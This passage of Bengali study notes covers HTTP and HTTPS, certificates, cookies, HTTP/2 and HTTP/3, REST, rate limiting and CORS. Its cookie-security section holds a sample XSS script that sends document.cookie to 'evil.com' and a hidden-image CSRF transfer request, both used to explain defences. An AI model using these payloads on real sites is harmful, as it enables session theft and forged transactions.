| Size | URL length-এ সীমিত (server/browser-নির্ভর, সাধারণত কয়েক KB) | কার্যত বড় |
| Safe / idempotent | Yes / Yes | No / No |
| Cache, bookmark, history | হয় | সাধারণত না |
| Reload | নীরবে আবার পাঠায় | Browser "resubmit?" সতর্ক করে |
| Security | URL server log, history, `Referer`-এ থেকে যায় | Body log-এ সাধারণত থাকে না |

**Exam trap:** POST নিজে encrypted বা "secure" নয় — HTTP-তে দুটোই plaintext, HTTPS-এ দুটোই encrypted (তবে GET-এর URL log-এ থেকে যায়)।

### What happens in an HTTPS handshake (summary)?

1. TCP 3-way handshake to port 443 (বিস্তারিত: TCP Handshakes chapter)।
2. **ClientHello** — supported versions, cipher suites, key share, **SNI** (hostname), **ALPN** (`h2`/`http/1.1`)।
3. **ServerHello** + encrypted **Certificate chain**, **CertificateVerify**, **Finished**।
4. Client certificate chain validate করে (নিচে), signature ও Finished যাচাই করে।
5. দুই পক্ষ ECDHE shared secret থেকে symmetric key derive করে; client Finished পাঠায়।
6. Encrypted HTTP request/response — নতুন connection-এ TLS 1.3 মোট 1 RTT, TLS 1.2 মোট 2 RTT।

**Exam trap:** SNI ClientHello-তে থাকে, তাই encrypted নয় (ECH ছাড়া) — network observer hostname দেখতে পারে, URL path নয়।

### What is a Certificate Authority and how does the certificate chain work?

```mermaid
flowchart TB
    Root[Root CA<br/>self-signed, browser/OS trust store-এ] -->|signs| Inter[Intermediate CA]
    Inter -->|signs| Leaf[Leaf / end-entity cert<br/>SAN: www.example.com]
    Server[Server sends] -.-> Leaf
    Server -.-> Inter
```

- **CA** একটি trusted third party যে domain-এর নিয়ন্ত্রণ (বা organization) যাচাই করে certificate sign করে। Browser/OS-এর **trust store**-এ root CA-গুলো আগে থেকে থাকে।
- Root CA-র private key offline রাখা হয়; দৈনন্দিন signing করে **intermediate CA**। Server leaf + intermediate(s) পাঠায়, root পাঠায় না।
- Validation level: **DV** (শুধু domain control), **OV** (organization যাচাই), **EV** (extended যাচাই)।

Browser যা যাচাই করে:
1. Chain: প্রতিটি certificate-এর signature তার issuer-এর public key দিয়ে valid, এবং chain একটি trusted root-এ শেষ।
2. Validity period (notBefore–notAfter)।
3. Hostname **SAN (Subject Alternative Name)**-এ আছে (CN matching deprecated); wildcard `*.example.com` শুধু এক level।
4. Key usage / extended key usage = server authentication।
5. Revocation অবস্থা।

| Revocation method | কীভাবে | সমস্যা |
|---|---|---|
| CRL | CA revoked serial number-এর signed list প্রকাশ করে | List বড়, update দেরি |
| OCSP | Client CA-র responder-কে নির্দিষ্ট cert সম্পর্কে জিজ্ঞাসা করে | Latency, privacy (CA জানে আপনি কোন site খুলছেন) |
| OCSP stapling | Server CA-র signed OCSP response নিজেই handshake-এ জুড়ে দেয় | Server-কে নিয়মিত refresh করতে হয় |

- **SNI (Server Name Indication):** এক IP-তে অনেক HTTPS site থাকলে server কোন certificate দেবে, তা ClientHello-র SNI দেখে ঠিক করে।

**Exam trap:** Server root certificate পাঠায় না — client-এর trust store-এ থাকে। Intermediate না পাঠালে "incomplete chain" error হয়।

---

## 103. What are cookies, and how are they used in HTTP/HTTPS communication?

```mermaid
sequenceDiagram
    participant B as Browser
    participant S as Server
    B->>S: POST /login
    S-->>B: Set-Cookie session=abc#59; HttpOnly#59; Secure#59; SameSite=Lax
    Note over B: Store cookie under domain/path rules
    B->>S: GET /dashboard plus Cookie session=abc
    S-->>B: Authenticated response
```

> Cookie হলো **ছোট্ট data piece** যা Server browser এ রেখে যায় — পরের request এ browser সেটা ফেরত পাঠায়। এভাবে server "মনে রাখে" আপনি কে।

#### কেন Cookie দরকার?

HTTP **stateless** — প্রতিটা request আলাদা, server কিছু মনে রাখে না:

```text
Request 1: "আমি login করলাম" → Server: ✅
Request 2: "আমার profile দাও" → Server: "আপনি কে??" 😕
HTTP নিজে মনে রাখতে পারে না!
```

Cookie এই সমস্যা solve করে:

```text
Login → Server cookie দিলো → Browser save করলো
পরের request → Browser cookie পাঠালো → Server চিনলো ✅
```

---

#### Cookie কীভাবে Set হয়?

#### Server → Browser (Set-Cookie header)

```text
HTTP/1.1 200 OK
Set-Cookie: session_id=abc123; Max-Age=3600; Secure; HttpOnly
Set-Cookie: theme=dark; Max-Age=86400
Set-Cookie: lang=bn; Path=/
```

#### Browser → Server (Cookie header)

```text
GET /dashboard HTTP/1.1
Host: example.com
Cookie: session_id=abc123; theme=dark; lang=bn
```

প্রতিটা request এ **automatically** পাঠায়!

---

#### Cookie এর Anatomy

```text
Set-Cookie: session_id=abc123; Max-Age=3600; Domain=example.com; Path=/; Secure; HttpOnly; SameSite=Strict
├── Name=Value     → session_id=abc123    (actual data)
├── Max-Age        → 3600 seconds         (কতক্ষণ থাকবে)
├── Domain         → example.com          (কোন domain এ পাঠাবে; দিলে subdomain-এও যায়, না দিলে host-only)
├── Path           → /                    (কোন path এ পাঠাবে)
├── Secure         → HTTPS only           (HTTP তে পাঠাবে না)
├── HttpOnly       → JS access নেই        (XSS-এ cookie চুরি ঠেকায়)
└── SameSite       → Strict/Lax/None      (CSRF থেকে বাঁচায়)
```

---

#### Cookie এর Types

#### 1. Session Cookie

```text
Set-Cookie: session_id=abc123
(No Max-Age, No Expires)
→ Browser বন্ধ হলেই delete হয়
→ Temporary, RAM এ থাকে
→ Login session এর জন্য
```

#### 2. Persistent Cookie

```text
Set-Cookie: remember_me=xyz; Max-Age=2592000
                              ↑
                           30 days
→ Browser বন্ধ হলেও থাকে
→ Disk এ save হয়
→ "Remember me" feature এর জন্য
```

#### 3. Secure Cookie

```text
Set-Cookie: token=abc; Secure
→ শুধু HTTPS connection এ পাঠাবে
→ HTTP তে পাঠাবে না
→ Man-in-the-middle থেকে বাঁচায়
```

#### 4. HttpOnly Cookie

```text
Set-Cookie: session=abc; HttpOnly
→ JavaScript এ access নেই!
document.cookie → session দেখাবে না ✅
কেন দরকার?
XSS attack এ attacker JS inject করে cookie চুরি করে।
HttpOnly থাকলে JS দিয়ে access করাই যাবে না! ✅
```

#### 5. SameSite Cookie

```text
SameSite=Strict → শুধু same site এর request এ পাঠাও
SameSite=Lax    → Same site + cross-site top-level navigation (শুধু GET-এর মতো safe method)
SameSite=None   → সব জায়গায় (Secure লাগবে সাথে)
CSRF attack থেকে বাঁচায়!
```

---

#### Cookie এর Use Cases

#### 1. Authentication / Session

```text
Login করলে:
Server → Set-Cookie: session_id=xyz123; HttpOnly; Secure
পরের request এ:
Browser → Cookie: session_id=xyz123
Server  → "xyz123 মানে user=rakib, logged in ✅"
```

#### 2. Personalization

```text
Theme বদললে:
Server → Set-Cookie: theme=dark; Max-Age=31536000
পরে আসলে:
Browser → Cookie: theme=dark
Server  → Dark mode দেখাও ✅
```

#### 3. Shopping Cart

```text
Item add করলে:
Set-Cookie: cart=item1,item2,item3
Login না করলেও cart মনে থাকে ✅
```

#### 4. Tracking / Analytics

```text
Google Analytics:
Set-Cookie: _ga=GA1.2.123456789; Max-Age=63072000
আপনার behavior track করে:
কোন page দেখলে, কতক্ষণ, কোথা থেকে এলে...
```

---

#### Cookie এর Security Risks

#### 1. XSS (Cross-Site Scripting)

```text
Attacker malicious JS inject করে:
<script>
  fetch('evil.com?cookie=' + document.cookie)
</script>
Cookie চুরি! 😱
Defense: HttpOnly flag (cookie চুরি ঠেকায়, XSS নিজে নয়) ✅
```

#### 2. CSRF (Cross-Site Request Forgery)

```text
আপনি bank.com এ logged in।
Evil site এ গেলে:
<img src="bank.com/transfer?to=attacker&amount=10000" alt="Hidden malicious transfer request">
Browser automatically cookie পাঠায়! 😱
Defense: SameSite (Lax/Strict) + CSRF token; GET দিয়ে state বদলাবেন না ✅
```

#### 3. Man-in-the-Middle

```text
HTTP connection এ cookie plaintext এ যায়:
"Cookie: session_id=abc123" ← attacker দেখে!
Defense: Secure flag + HTTPS ✅
```

---

#### First-Party vs Third-Party Cookies

```text
আপনি আছেন: example.com
First-Party Cookie:
Set by: example.com → example.com এই কাজে লাগে
→ Login, cart, preferences
→ Generally fine ✅
Third-Party Cookie:
Set by: ads.google.com → example.com visit এ
→ Cross-site tracking
→ Advertiser আপনাকে সব জায়গায় follow করে 😱
→ Safari, Firefox default-এ block করে; Chrome deprecation পরিকল্পনা থেকে সরে এসেছে ⚠️
```

---

#### Cookie vs LocalStorage vs SessionStorage

```text
Feature      Cookie              LocalStorage    SessionStorage
────────────────────────────────────────────────────────────────
Size         4KB                 5-10MB          5-10MB
Expiry       Manual set          Never           Tab close এ
Server এ     ✅ Auto send        ❌ না            ❌ না
JS Access    ✅ (HttpOnly ছাড়া)    ✅              ✅
Secure Flag  ✅                  ❌              ❌
Use Case     Auth, session       App data        Temp data
```

---

#### Full Cookie Flow

```text
1. First Visit:
Browser ──GET /──────────────▶ Server
Browser ◀──200 OK─────────────
        ◀──Set-Cookie: id=123─
2. Cookie Saved:
Browser 💾 id=123
3. Next Request:
Browser ──GET /dashboard──────▶ Server
        ──Cookie: id=123──────▶
                                "id=123 = rakib ✅"
        ◀──200 OK (dashboard)──
4. Logout:
Server → Set-Cookie: id=; Max-Age=0  ← cookie delete!
```

---

#### মনে রাখুন

```text
Cookie = Server এর দেওয়া "পরিচয়পত্র" 🪪
Server দেয়     → Set-Cookie header
Browser রাখে   → disk/memory তে
Browser পাঠায় → প্রতিটা request এ automatically
Server চেনে   → "ও! আপনি rakib!"
Security:
HttpOnly  → XSS থেকে বাঁচো
Secure    → HTTP sniffing থেকে বাঁচো
SameSite  → CSRF থেকে বাঁচো 🔒
```

### What is the difference between HttpOnly, Secure, and SameSite cookie attributes?

ডেভেলপাররা কুকি সেট করার সময় কিছু ফ্ল্যাগ ব্যবহার করেন সিকিউরিটি বাড়াতে:
- **HttpOnly:** এই কুকিটি ফ্রন্টএন্ডের জাভাস্ক্রিপ্ট (যেমন `document.cookie`) দিয়ে অ্যাক্সেস বা চুরি করা যাবে না। এটি শুধু সার্ভারেই যাবে। এটি XSS আক্রমণ থেকে সেশন টোকেন বাঁচায়।
- **Secure:** এই কুকিটি শুধুমাত্র HTTPS কানেকশনের ওপর দিয়েই পাস হবে। প্লেইন HTTP তে ব্রাউজার এটি পাঠাবে না।
- **SameSite:** এটি (যেমন `SameSite=Strict` বা `Lax`) বলে দেয় যে এই কুকিটি অন্য কোনো থার্ড-পার্টি ডোমেইন থেকে রিকোয়েস্ট এলে (Cross-site Request) পাঠানো হবে না। ("Site" = scheme + registrable domain বা eTLD+1 — তাই `a.example.com` ও `b.example.com` same-site, যদিও cross-origin।) এটি মূলত CSRF (Cross-Site Request Forgery) অ্যাটাক প্রতিরোধ করে।

### What is a session cookie vs a persistent cookie?

- **Session Cookie:** এই কুকিতে কোনো মেয়াদ বা Expiration date সেট করা থাকে না। ইউজার ব্রাউজার বা সাইট ক্লোজ করে দিলেই মেমোরি থেকে এই কুকি মুছে যায় (তবে browser-এর "session restore" চালু থাকলে টিকে থাকতে পারে)।
- **Persistent Cookie:** এতে একটি নির্দিষ্ট Expiration date (যেমন 1 মাস) উল্লেখ থাকে। ব্রাউজার বন্ধ করলেও 1 মাসের জন্য ব্রাউজার হার্ডডিস্কে এটি সেভ করে রাখে ("Remember Me" ফিচারের জন্য কাজে লাগে)।

**Exam trap:** Expires ও Max-Age দুটো থাকলে Max-Age প্রাধান্য পায়; `Max-Age=0` = delete। `SameSite=None` দিলে `Secure` বাধ্যতামূলক। Browser server-এ শুধু name=value পাঠায়, attribute নয়।

---

## 104. What is the role of HTTP/2 and HTTP/3 in improving web performance?

```mermaid
flowchart TB
    H1[HTTP/1.1] -->|multiple connections or ordered pipeline| HOL1[Application-level waiting]
    H2[HTTP/2 over one TCP connection] --> Streams[Multiplexed HTTP streams]
    Streams --> HOL2[TCP packet loss can pause all streams]
    H3[HTTP/3 over QUIC] --> QStreams[Independent QUIC streams]
    QStreams --> Loss[Loss mainly pauses affected stream]
```

আধুনিক ওয়েব পেজ অনেক ভারী, তাতে প্রচুর সিএসএস, জেএস (JS) এবং ছবি থাকে।
- **HTTP/2** একটিমাত্র TCP কানেকশনের মাধ্যমে একসাথে অনেকগুলো রিকোয়েস্ট প্যারালালি পাঠায় (Multiplexing) এবং সার্ভার চাইলে ফাইল রিকোয়েস্ট করার আগেই পুশ করতে পারে (Server Push — তবে এখন কার্যত deprecated; Chrome সরিয়ে দিয়েছে, বিকল্প `103 Early Hints`)। Header compress হয় **HPACK** দিয়ে (HTTP/3-এ **QPACK**)।
- **HTTP/3** TCP-কে সরিয়ে QUIC (UDP-ভিত্তিক) নিয়ে আসে। এতে মোবাইলে নেটওয়ার্ক সুইচিং (ওয়াইফাই থেকে ডাটা) হলে IP বদলালেও কানেকশন বিচ্ছিন্ন হয় না, কারণ QUIC connection চেনে IP/port দিয়ে নয়, **Connection ID** দিয়ে (connection migration); এবং কানেকশন সেটআপে কম RTT লাগে।

### How does HTTP/2 multiplexing reduce HTTP/1.1 blocking, and what blocking remains?

- **সমস্যা (HTTP/1.1):** ব্রাউজার যদি একই কানেকশনে প্রথমে একটি 5 মেগাবাইটের ছবি এবং তারপর একটি ছোট্ট CSS ফাইল রিকোয়েস্ট করে, তবে আগে ওই ছবি সম্পূর্ণ ডাউনলোড না হওয়া পর্যন্ত CSS ফাইলটি ডাউনলোডের অপেক্ষায় হোল্ড করে বসে থাকত। একে হেড-অফ-লাইন ব্লকিং (Head-of-Line Blocking) বলে।
- **সমাধান ও সীমা:** HTTP/2 binary frame interleave করে, তাই application-level stream একে অপরের response শেষ হওয়ার জন্য অপেক্ষা করে না। কিন্তু সব stream একই TCP connection-এ থাকায় একটি TCP packet loss হলে missing byte retransmit না হওয়া পর্যন্ত connection-এর পরের bytes আটকে যেতে পারে। HTTP/3-এর QUIC independent stream দিয়ে এই transport-level head-of-line blocking কমায়।

### What is QUIC and how does HTTP/3 use it?

**QUIC (Quick UDP Internet Connections)** প্রোটোকলটি ট্রান্সপোর্ট লেয়ার হিসেবে HTTP/3 তে কাজ করে।
- TCP তে প্যাকেট লস হলে পুরো মাল্টিপ্লেক্সড স্ট্রিমকে আটকে রেখে রিট্রান্সমিশনের জন্য হোল্ড করতে হতো। QUIC UDP-এর উপর নিজস্ব independent stream রাখে (প্রতিটি stream-এর ordering আলাদা)। ফলে যদি একটি স্ট্রিমে ফ্রেম লস হয়, তবে শুধু সেই স্ট্রিমটি অপেক্ষায় থাকে, বাকি স্ট্রিমগুলোর ডেটা ট্রান্সফার চলতে থাকে (TCP-তে থাকা head-of-line blocking দূর করে)।
- পাশাপাশি, QUIC-এর ভেতরেই বিল্ট-ইনভাবে TLS 1.3 এনক্রিপশন থাকে, তাই সিকিউরিটির জন্য এক্সট্রা রাউন্ড-ট্রিপ সময় লাগে না।

**Exam trap:** HOL blocking দূর হয় QUIC-এর per-stream ordering-এর কারণে, শুধু "UDP ব্যবহারের" কারণে নয়। HPACK = HTTP/2, QPACK = HTTP/3। QUIC নিজে reliable ও সবসময় encrypted (TLS 1.3)।

---

## 105. How do backend developers implement RESTful APIs using HTTP methods?

ব্যাকএন্ড ডেভেলপাররা সাধারণত HTTP এর বিল্ট-ইন মেথডগুলো ব্যবহার করে ডাটাবেসের CRUD (Create, Read, Update, Delete) অপারেশনগুলো ম্যাপ করেন, যাকে RESTful API বলা হয়।
- `POST` = Create (নতুন রিসোর্স তৈরি করা)
- `GET` = Read (ডেটা পড়া বা ফেচ করা)
- `PUT / PATCH` = Update (বিদ্যমান ডেটা পরিবর্তন করা)
- `DELETE` = Delete (ডেটা মুছে ফেলা)

### What is the difference between PUT and PATCH?

- **PUT:** এটি পুরো রিসোর্সকে বা ডেটাকে রিপ্লেস (Replace) বা ওভাররাইট করে দেয়। যদি আপনি ইউজার অবজেক্ট আপডেট করেন এবং শুধু নাম পাঠান, তবে PUT ইউজারের বাকি ডাটা মুছে শুধু নাম আপডেট করবে। Resource না থাকলে PUT ওই URI-তে নতুন resource create-ও করতে পারে (URI client ঠিক করে; POST-এ server ঠিক করে)।
- **PATCH:** এটি পার্শিয়াল বা আংশিক আপডেট (Partial Update) করে। ইউজারের শুধু নাম পাঠালে, এটি নাম পরিবর্তন করে কিন্তু ইউজারের ইমেইল বা অন্যান্য আগের ডেটা অক্ষত রাখবে।

### What is idempotency and which HTTP methods are idempotent?

**Idempotency (আইডেমপোটেন্সি)** হলো এমন একটি বৈশিষ্ট্য যেখানে আপনি একই রিকোয়েস্ট একবার করুন বা কয়েক শতবার করুন, সার্ভারের ডাটার স্ট্যাটাস বা পরিণতি সর্বদা একই রকম থাকবে।
- **Idempotent Methods:** `GET`, `PUT`, `DELETE`, `HEAD`, `OPTIONS`, `TRACE` (একটি জিনিস 10 বার ডিলিট কমান্ড দিলেও সেটি ডিলিটই থাকবে, নতুন করে কিছু হবে না)।
- **Non-Idempotent Methods:** `POST`, `PATCH` (আপনি 10 বার POST করলে ডাটাবেসে 10টি নতুন সারি তৈরি হবে; PATCH-ও নির্ভর করে implementation-এর ওপর)।

**Exam trap:** Idempotent মানে একই server state, একই response নয় — DELETE-এর দ্বিতীয় call 404 দিলেও idempotent। Safe methods (GET, HEAD, OPTIONS, TRACE) সবই idempotent, কিন্তু PUT/DELETE idempotent হলেও safe নয়। POST নিরাপদে retry করতে `Idempotency-Key` header ব্যবহার হয়।

---

## 106. What is the role of rate limiting in HTTP-based APIs, and how is it implemented?

```mermaid
flowchart LR
    Req[API request] --> Key[Identify key: user, token or IP]
    Key --> Store[(Shared counter or token bucket)]
    Store --> Decision{Limit available?}
    Decision -->|yes| API[Serve request]
    Decision -->|no| R429[429 plus Retry-After]
```

**Rate Limiting** হলো কোনো ইউজার বা আইপিকে নির্দিষ্ট সময়ের মধ্যে একটি লিমিটের বেশি API কল করতে না দেওয়া (যেমন: মিনিটে 100 রিকোয়েস্ট)। এটি সার্ভারকে স্প্যামিং, ব্রুট-ফোর্স অ্যাটাক, এবং DDoS আক্রমণ থেকে রক্ষা করে সার্ভারের পারফরম্যান্স স্বাভাবিক রাখে।

### What are common rate limiting algorithms (token bucket, leaky bucket, sliding window)?

- **Fixed Window Counter:** প্রতিটি clock window-এ (যেমন 12:00–12:01) একটি counter; limit ছাড়ালে reject। সহজ, কিন্তু window boundary-তে 2× burst সম্ভব।
- **Token Bucket:** প্রতিটি ইউজারের বালতিতে নির্দিষ্ট সংখ্যক (capacity) টোকেন থাকে। রিকোয়েস্ট এলে টোকেন মাইনাস হয়। টোকেন একটি **স্থির হারে** (যেমন প্রতি সেকেন্ডে 2টি) capacity পর্যন্ত রিফিল হয় — তাই capacity পর্যন্ত burst সম্ভব, কিন্তু গড় rate সীমিত।
- **Leaky Bucket:** বালতির নিচে একটি ছিদ্র থাকে যেখান দিয়ে ফিক্সড রেটে রিকোয়েস্টগুলো সার্ভারে ড্রপ হয় (যেমন প্রতি সেকেন্ডে 2টি)। ইউজার অতিরিক্ত রিকোয়েস্ট করলে বালতি উপচে পড়ে (Discard) যায়। এটি ট্রাফিককে খুব স্মুথ রাখে।
- **Sliding Window:** এটি ফিক্সড উইন্ডোর (যেমন 12:00 থেকে 12:01) সীমাবদ্ধতা কাটিয়ে একটি চলমান সময়ের ফ্রেম (যেমন গত 60 সেকেন্ডে) ব্যবহার করে রিকোয়েস্ট কাউন্ট করে, ফলে fixed window-এর boundary-তে 2× burst সমস্যা থাকে না।

#### Worked numericals (limit 100 requests/minute)

```text
Fixed window boundary problem:
12:00:59 → 100 requests (allowed), 12:01:00 → 100 requests (new window, allowed)
→ 2 সেকেন্ডে 200 requests

Sliding window counter (current window-এর 15 s পার হয়েছে, অর্থাৎ 25%):
previous window = 80, current = 30
estimate = 80 × (1 - 0.25) + 30 = 60 + 30 = 90 < 100 → allow

Token bucket (capacity 10, refill 2 tokens/s):
শুরুতে 10টি request একসাথে চলবে (burst), তারপর টেকসই হার 2 requests/s
```

### How do you implement distributed rate limiting across multiple API servers?

যদি ব্যাকএন্ডে একাধিক সার্ভার বা মাইক্রোসার্ভিস (load balanced) থাকে, তবে লোকাল মেমোরি দিয়ে রেট লিমিট করলে কাজ হবে না।
- **সমাধান:** সমস্ত সার্ভার একটি সেন্ট্রাল ডেটাবেস বা ইন-মেমরি ক্যাশিং সিস্টেম (যেমন **Redis**) ব্যবহার করে রিকোয়েস্ট কাউন্ট করে। যখন ইউজার A সার্ভার-1 এ হিট করে, Redis এ কাউন্ট বাড়ে, আবার সার্ভার-2 এ হিট করলেও Redis থেকেই চেক হয়। Counter update **atomic** হতে হবে — Redis `INCR` + `EXPIRE`, অথবা token bucket logic একটি Lua script-এ; নইলে "GET তারপর SET" race condition-এ limit পেরিয়ে যায়।

**Exam trap:** Token bucket burst allow করে; leaky bucket output rate fixed রাখে। Token bucket পুরো bucket একবারে refill করে না — নিয়মিত হারে token যোগ হয়। Rate limit-এ সঠিক code 429 (সাথে `Retry-After`), 503 নয়।

---

## 107. How do backend developers handle CORS (Cross-Origin Resource Sharing) in web applications?

```mermaid
sequenceDiagram
    participant B as Browser at frontend.example
    participant A as api.example
    B->>A: OPTIONS preflight with Origin and requested method
    A-->>B: Allowed origin, methods and headers
    alt policy permits request
        B->>A: Actual cross-origin request
        A-->>B: Response with matching CORS headers
    else policy rejects request
        Note over B: Browser does not expose response to script
    end
```

ব্রাউজারে একটি বিল্ট-ইন সিকিউরিটি সিস্টেম আছে যাকে বলা হয় Same-Origin Policy (SOP)। এটি একটি ডোমেইনকে (যেমন `frontend.com`) অন্য কোনো ডোমেইনের (যেমন `api.com`) ডাটা এক্সেস করতে দেয় না। আসলে তুলনা হয় **origin** দিয়ে: origin = scheme + host + port — `https://a.com`, `http://a.com`, `https://a.com:8443`, `https://api.a.com` চারটিই ভিন্ন origin।
- ব্যাকএন্ড ডেভেলপাররা সার্ভার রেসপন্সে **CORS Headers** যুক্ত করে ব্রাউজারকে জানান যে "আমি নিরাপদ, আপনি অমুক ডোমেইনকে আমার ডাটা এক্সেস করতে দিন"।

### What is a CORS preflight request and when is it triggered?

**Preflight Request** হলো ব্রাউজারের পাঠানো একটি ডামি বা চেক রিকোয়েস্ট।
- যখনই ব্রাউজার দেখে যে মূল রিকোয়েস্টটি কোনো সিম্পল রিকোয়েস্ট নয় (যেমন `PUT`, `DELETE` মেথড, অথবা কাস্টম হেডার বা বডিতে JSON পাঠানো হচ্ছে), তখন মূল রিকোয়েস্টটি পাঠানোর আগে ব্রাউজার অটোমেটিক একটি `OPTIONS` রিকোয়েস্ট সার্ভারে পাঠায়।
- এটি মূলত সার্ভারকে জিজ্ঞেস করে, "আমি কি এই ধরনের ডেটা অমুক মেথড দিয়ে পাঠাতে পারি?" সার্ভার অনুমতি দিলে তবেই মূল ডেটা পাঠানো হয়।

### What is the difference between simple CORS requests and preflighted requests?

- **Simple Requests:** যদি মেথড `GET`, `POST` বা `HEAD` হয় এবং হেডারগুলোতে শুধু বেসিক জিনিস থাকে (যেমন `Content-Type` শুধু `application/x-www-form-urlencoded`, `multipart/form-data` বা `text/plain`), তবে ব্রাউজার সরাসরি রিকোয়েস্ট পাঠিয়ে দেয়। কোনো প্রাক-চেক বা Preflight এর দরকার হয় না।
- **Preflighted Requests:** যদি কন্টেন্ট টাইপ `application/json` হয়, বা রিকোয়েস্টে `Authorization` (টোকেন) হেডার থাকে, তবে ব্রাউজার অবশ্যই আগে `OPTIONS` রিকোয়েস্ট বা Preflight পাঠাবে।

### How do you securely configure CORS headers in production?

Credential বা private data-সহ API-তে `Access-Control-Allow-Origin: *` ব্যবহার করা উচিত নয়। তবে intentionally public, credential-less resource-এর ক্ষেত্রে wildcard বৈধ হতে পারে। CORS authentication নয় এবং request পাঠানো সম্পূর্ণ বন্ধও করে না; browser কোন origin-কে response পড়তে দেবে সেটি নিয়ন্ত্রণ করে।
- **নিরাপদ কনফিগারেশন:**
  - `Access-Control-Allow-Origin: https://mywebsite.com` (শুধুমাত্র ফিক্সড ফ্রন্টএন্ড ডোমেইন উল্লেখ করা)।
  - `Access-Control-Allow-Methods: GET, POST` (শুধু দরকারি মেথডগুলো অ্যালাউ করা)।
  - যদি ইউজার কুকি বা সেশন ট্র্যাকিং দরকার হয়, তবে `Access-Control-Allow-Credentials: true` এনাবল করতে হয় (client-এ `credentials: 'include'`)। তখন `Access-Control-Allow-Origin` **`*` হতে পারবে না** — exact origin দিতে হবে।
  - Request-এর `Origin` দেখে dynamic ACAO দিলে **`Vary: Origin`** যোগ করুন, নইলে CDN/cache এক origin-এর response অন্য origin-কে দিয়ে দিতে পারে।
  - `Access-Control-Max-Age` দিলে browser preflight-এর ফল cache করে, বারবার OPTIONS পাঠায় না।

**Exam trap:** CORS authentication বা CSRF protection নয় — simple cross-origin request server-এ পৌঁছায় ও execute হয়; browser শুধু response script-কে দেখায় না। `Content-Type: application/json` সহ POST preflight trigger করে। `Access-Control-Allow-Origin: *` ও `Access-Control-Allow-Credentials: true` একসাথে browser প্রত্যাখ্যান করে।
